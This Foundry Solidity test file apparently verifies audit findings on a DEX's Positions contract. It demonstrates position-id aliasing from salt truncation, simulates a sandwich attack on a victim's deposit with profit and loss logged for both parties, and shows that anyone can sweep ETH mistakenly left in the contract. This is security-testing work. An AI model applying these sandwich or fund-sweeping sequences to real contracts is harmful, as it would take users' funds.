// SPDX-License-Identifier: UNLICENSED
pragma solidity >=0.8.30;

import {Test, console} from "forge-std/Test.sol";
import {MockERC20} from "../../../lib/solady/test/utils/mocks/MockERC20.sol";
import {Core} from "../../../src/Core.sol";
import {Positions} from "../../../src/Positions.sol";
import {Router} from "../../../src/Router.sol";
import {ICore} from "../../../src/interfaces/ICore.sol";
import {CoreLib} from "../../../src/libraries/CoreLib.sol";
import {PoolKey} from "../../../src/types/poolKey.sol";
import {createConcentratedPoolConfig} from "../../../src/types/poolConfig.sol";
import {SqrtRatio} from "../../../src/types/sqrtRatio.sol";
import {tickToSqrtRatio} from "../../../src/math/ticks.sol";
import {maxLiquidity} from "../../../src/math/liquidity.sol";

/// P4 items on BasePositions: ?-D02 / E-S14 (192-bit salt), A-D02 (deposit sandwich), E-S10 (ETH sent to
/// withdrawProtocolFees). Real Core / Positions / Router; tokens are plain solady MockERC20.
contract P4Positions is Test {
    using CoreLib for *;

    Core core;
    Positions positions;
    Router router;
    address token0;
    address token1;
    PoolKey key;
    address lp = makeAddr("lp");
    address victim = makeAddr("victim");
    address attacker = makeAddr("attacker");
    uint64 constant FEE = uint64((uint256(1) << 64) * 3 / 1000); // 0.3%

    function setUp() public {
        vm.warp(1 << 20);
        core = new Core();
        positions = new Positions(ICore(payable(address(core))), address(this), 0, 0);
        router = new Router(ICore(payable(address(core))));
        address a = address(new MockERC20("A", "A", 18));
        address b = address(new MockERC20("B", "B", 18));
        (token0, token1) = a < b ? (a, b) : (b, a);
        key = PoolKey({token0: token0, token1: token1, config: createConcentratedPoolConfig(FEE, 10, address(0))});
        positions.maybeInitializePool(key, 0);
        address[3] memory us = [lp, victim, attacker];
        for (uint256 i; i < 3; i++) {
            MockERC20(token0).mint(us[i], 1e30);
            MockERC20(token1).mint(us[i], 1e30);
            vm.startPrank(us[i]);
            MockERC20(token0).approve(address(positions), type(uint256).max);
            MockERC20(token1).approve(address(positions), type(uint256).max);
            MockERC20(token0).approve(address(router), type(uint256).max);
            MockERC20(token1).approve(address(router), type(uint256).max);
            vm.stopPrank();
        }
        vm.prank(lp);
        positions.mintAndDeposit(key, -400000, 400000, 1e24, 1e24, 0);
    }

    function _value(address who) internal view returns (uint256) {
        return MockERC20(token0).balanceOf(who) + MockERC20(token1).balanceOf(who); // price 1 at tick 0
    }

    // ---------------------------------------------------------------- ?-D02 / E-S14
    function test_D02_S14_saltTruncationAliasNotUsable() public {
        vm.prank(victim);
        (uint256 id, uint128 liq,,) = positions.mintAndDeposit(key, -1000, 1000, 1e21, 1e21, 0);
        uint256 alias_ = id ^ (uint256(1) << 255); // same low 192 bits, different NFT id
        (uint128 aliasLiq,,,,) = positions.getPositionFeesAndLiquidity(alias_, key, -1000, 1000);
        assertEq(aliasLiq, liq, "alias id reads the same Core position (truncation is real)");

        // but nobody can act through the alias: it is not minted and cannot be minted by choice
        vm.prank(attacker);
        vm.expectRevert();
        positions.withdraw(alias_, key, -1000, 1000, liq);
        // ids come only from keccak(minter, salt, chainid, this): matching 192 target bits needs ~2^192 tries
        for (uint256 s; s < 64; s++) {
            uint256 cand = positions.saltToId(attacker, bytes32(s));
            assertTrue(uint192(cand) != uint192(id));
        }
        vm.prank(attacker);
        vm.expectRevert();
        positions.deposit(alias_, key, -1000, 1000, 1e18, 1e18, 0);
    }

    // ---------------------------------------------------------------- A-D02
    function _sandwich(uint256 tolBps, int32 targetTickIfNoBound)
        internal
        returns (int256 victimPnl, int256 attackerPnl, int32 movedTo)
    {
        int32 lo = -100000;
        int32 hi = 100000;
        uint128 a = 1e22;
        uint128 L0 = maxLiquidity(tickToSqrtRatio(0), tickToSqrtRatio(lo), tickToSqrtRatio(hi), a, a);
        uint128 minL = uint128(uint256(L0) * (10000 - tolBps) / 10000);

        // attacker picks the largest upward move the victim's minLiquidity still accepts
        movedTo = 0;
        if (tolBps >= 10000) {
            movedTo = targetTickIfNoBound;
        } else {
            for (int32 t = 10; t < 200000; t += 10) {
                if (maxLiquidity(tickToSqrtRatio(t), tickToSqrtRatio(lo), tickToSqrtRatio(hi), a, a) < minL) break;
                movedTo = t;
            }
        }
        uint256 v0 = _value(victim);
        uint256 x0 = _value(attacker);

        vm.prank(attacker);
        router.swap(key, true, int128(1e27), tickToSqrtRatio(movedTo), 0);
        vm.prank(victim);
        (uint256 id, uint128 liq, uint128 p0, uint128 p1) = positions.mintAndDeposit(key, lo, hi, a, a, minL);
        console.log("  tick at victim deposit", uint256(int256(core.poolState(key.toPoolId()).tick())));
        console.log("  victim paid token0", p0);
        console.log("  victim paid token1", p1);
        vm.prank(attacker);
        router.swap(key, false, int128(1e27), tickToSqrtRatio(0), 0);
        assertEq(core.poolState(key.toPoolId()).tick(), 0, "price restored"); // tick 0: valuing at par is exact
        vm.prank(victim);
        (uint128 w0, uint128 w1) = positions.withdraw(id, key, lo, hi, liq);
        console.log("  victim got token0", w0);
        console.log("  victim got token1", w1);

        victimPnl = int256(_value(victim)) - int256(v0);
        attackerPnl = int256(_value(attacker)) - int256(x0);
    }

    function test_AD02_sandwichBoundedByMinLiquidity() public {
        uint256 snap = vm.snapshotState();
        (int256 vp, int256 ap, int32 t) = _sandwich(100, 0); // victim accepts 1% less liquidity
        console.log("1% minLiquidity tolerance: price moved to tick", uint256(int256(t)));
        emit log_named_int("  victim pnl (wei, deposit 2e22)", vp);
        emit log_named_int("  attacker pnl (wei)", ap);
        vm.revertToState(snap);
        (vp, ap, t) = _sandwich(10000, 150000); // victim passes minLiquidity = 0
        console.log("minLiquidity = 0: price moved to tick", uint256(int256(t)));
        emit log_named_int("  victim pnl (wei, deposit 2e22)", vp);
        emit log_named_int("  attacker pnl (wei)", ap);
    }

    // ---------------------------------------------------------------- E-S10
    function test_ES10_ethSentWithWithdrawProtocolFeesSweptByAnyone() public {
        vm.deal(address(this), 1 ether); // this test contract is the Positions owner
        positions.withdrawProtocolFees{value: 1 ether}(token0, token1, 0, 0, address(this));
        assertEq(address(positions).balance, 1 ether, "ETH sent by the owner is left in Positions");
        uint256 before = attacker.balance;
        vm.prank(attacker);
        positions.refundNativeToken();
        assertEq(attacker.balance - before, 1 ether, "any caller takes the owner's ETH");
    }

    receive() external payable {}
}
